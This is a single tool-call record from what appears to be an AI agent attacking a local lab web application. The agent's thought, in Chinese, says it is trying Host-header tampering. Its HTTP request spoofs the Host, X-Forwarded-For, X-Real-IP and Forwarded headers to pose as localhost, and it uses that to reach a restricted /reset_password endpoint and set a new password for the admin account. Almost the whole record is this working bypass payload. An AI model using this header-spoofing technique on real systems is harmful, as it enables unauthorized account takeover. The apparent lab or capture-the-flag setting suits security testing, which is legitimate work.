# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 尝试Host头篡改绕过/reset_password本地限制

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, check if 403 changes to 200 or password reset success","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Host: localhost\nX-Forwarded-For: 127.0.0.1\nX-Real-IP: 127.0.0.1\nForwarded: for=127.0.0.1;host=localhost","keyword":"password","method":"GET","query-params":"username=admin\u0026newpassword=AdminNewPass123!","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32834/reset_password"},"human_readable_thought":"尝试Host头篡改绕过/reset_password本地限制","identifier":"reset_pwd_host_bypass","next_movements":[{"id":"reset_pwd_xff_test","op":"doing"}]}
```

